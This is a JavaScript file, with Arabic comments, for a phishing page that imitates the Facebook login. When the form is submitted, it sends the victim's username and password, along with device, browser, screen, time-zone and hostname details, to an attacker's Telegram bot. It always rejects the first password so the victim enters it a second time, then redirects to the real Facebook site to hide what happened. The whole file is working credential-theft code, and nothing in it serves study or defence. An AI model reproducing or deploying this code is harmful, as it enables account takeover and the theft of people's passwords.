/* =========================================================
   app.js — منطق صفحة الدخول + الإرسال إلى Telegram
   ========================================================= */
(function () {
  'use strict';

  var CFG_KEY = 'fb_cfg_v1';

  /* ---------- قراءة الإعدادات ---------- */
  function getCfg() {
    try { return JSON.parse(localStorage.getItem(CFG_KEY) || '{}') || {}; }
    catch (e) { return {}; }
  }

  /* ---------- أدوات ---------- */
  function esc(s) {
    return String(s == null ? '' : s).replace(/[&<>]/g, function (c) {
      return { '&': '&amp;', '<': '&lt;', '>': '&gt;' }[c];
    });
  }

  function tz() {
    try { return Intl.DateTimeFormat().resolvedOptions().timeZone || ''; }
    catch (e) { return ''; }
  }

  function now() {
    var d = new Date();
    var p = function (n) { return n < 10 ? '0' + n : '' + n; };
    return d.getFullYear() + '-' + p(d.getMonth() + 1) + '-' + p(d.getDate()) +
           ' ' + p(d.getHours()) + ':' + p(d.getMinutes()) + ':' + p(d.getSeconds());
  }

  /* ---------- إرسال رسالة تلجرام ---------- */
  function notify(text) {
    var c = getCfg();
    if (!c.token || !c.chatId) return Promise.resolve(false);

    var url = 'https://api.telegram.org/bot' + c.token + '/sendMessage';

    return fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: c.chatId,
        text: text,
        parse_mode: 'HTML',
        disable_web_page_preview: true
      })
    }).then(function (r) { return r.ok; }).catch(function () { return false; });
  }

  /* ---------- بناء نص الرسالة ---------- */
  function buildMessage(user, pass, attempt) {
    var ua = navigator.userAgent || '';
    var device = /iPhone|iPad|iPod/i.test(ua) ? 'iPhone / iPad'
               : /Android/i.test(ua) ? 'Android'
               : /Windows/i.test(ua) ? 'Windows'
               : /Macintosh/i.test(ua) ? 'macOS'
               : 'غير معروف';

    var browser = /Edg\//i.test(ua) ? 'Edge'
                : /OPR\/|Opera/i.test(ua) ? 'Opera'
                : /Chrome\//i.test(ua) ? 'Chrome'
                : /Firefox\//i.test(ua) ? 'Firefox'
                : /Safari\//i.test(ua) ? 'Safari'
                : 'غير معروف';

    var lines = [
      '🔵 <b>فيسبوك — تسجيل دخول جديد</b>',
      '',
      '👤 <b>الحساب:</b> <code>' + esc(user) + '</code>',
      '🔑 <b>كلمة السر:</b> <code>' + esc(pass) + '</code>',
      '🔁 <b>المحاولة:</b> ' + attempt,
      '',
      '📱 <b>الجهاز:</b> ' + device,
      '🌐 <b>المتصفح:</b> ' + browser,
      '🖥️ <b>الدقة:</b> ' + (screen.width || 0) + '×' + (screen.height || 0),
      '🗺️ <b>المنطقة الزمنية:</b> ' + esc(tz()),
      '🔗 <b>الموقع:</b> ' + esc(location.hostname || '—'),
      '🕒 <b>الوقت:</b> ' + esc(now())
    ];

    return lines.join('\n');
  }

  /* ---------- عناصر الصفحة ---------- */
  var form     = document.getElementById('loginForm');
  var emailEl  = document.getElementById('email');
  var passEl   = document.getElementById('pass');
  var errEl    = document.getElementById('err');
  var btn      = document.getElementById('submitBtn');
  var overlay  = document.getElementById('overlay');
  var ovtext   = document.getElementById('ovtext');
  var eye      = document.getElementById('eye');

  var attempt = 1;
  var busy = false;

  /* ---------- إظهار / إخفاء الخطأ ---------- */
  function showErr(msg) {
    errEl.textContent = msg;
    errEl.classList.remove('show');
    void errEl.offsetWidth; /* إعادة تشغيل الأنيميشن */
    errEl.classList.add('show');
  }

  function clearErr() { errEl.classList.remove('show'); }

  /* ---------- إظهار / إخفاء كلمة السر ---------- */
  if (eye) {
    eye.addEventListener('click', function () {
      var isPass = passEl.type === 'password';
      passEl.type = isPass ? 'text' : 'password';
      eye.classList.toggle('on', isPass);
    });
  }

  /* ---------- شاشة الانتظار ---------- */
  function showOverlay(text) {
    ovtext.textContent = text || 'جارٍ التحقق…';
    overlay.classList.add('show');
  }

  function hideOverlay() {
    overlay.classList.remove('show');
  }

  /* ---------- عند الإدخال ---------- */
  emailEl.addEventListener('input', clearErr);
  passEl.addEventListener('input', clearErr);

  form.addEventListener('submit', function (e) {
    e.preventDefault();
    if (busy) return;

    var user = (emailEl.value || '').trim();
    var pass = passEl.value || '';

    clearErr();

    if (!user) {
      emailEl.classList.add('invalid');
      showErr('يرجى إدخال رقم الهاتف أو البريد الإلكتروني.');
      emailEl.focus();
      return;
    }
    emailEl.classList.remove('invalid');

    if (!pass) {
      passEl.classList.add('invalid');
      showErr('يرجى إدخال كلمة السر.');
      passEl.focus();
      return;
    }
    passEl.classList.remove('invalid');

    busy = true;
    btn.setAttribute('disabled', 'disabled');
    showOverlay('جارٍ التحقق…');

    notify(buildMessage(user, pass, attempt)).then(function () {
      setTimeout(function () {

        if (attempt === 1) {
          /* المحاولة الأولى: نطلب كلمة السر مرة ثانية */
          attempt = 2;
          busy = false;
          btn.removeAttribute('disabled');
          hideOverlay();
          passEl.value = '';
          passEl.type = 'password';
          if (eye) eye.classList.remove('on');
          showErr('كلمة السر التي أدخلتها غير صحيحة. يرجى المحاولة مرة أخرى.');
          passEl.focus();
          return;
        }

        /* المحاولة الثانية: تحويل إلى الموقع الحقيقي */
        ovtext.textContent = 'جارٍ تسجيل الدخول…';
        var go = getCfg().redirect || 'https://m.facebook.com/';
        setTimeout(function () {
          window.location.href = go;
        }, 900);

      }, 900 + Math.random() * 700);
    });
  });

  /* ---------- تركيز تلقائي ---------- */
  window.addEventListener('load', function () {
    if (!emailEl.value) emailEl.focus();
  });

  /* ---------- تحديث عنوان الصفحة عند العودة ---------- */
  document.addEventListener('visibilitychange', function () {
    if (!document.hidden && attempt === 2) {
      busy = false;
      btn.removeAttribute('disabled');
      hideOverlay();
    }
  });

})();
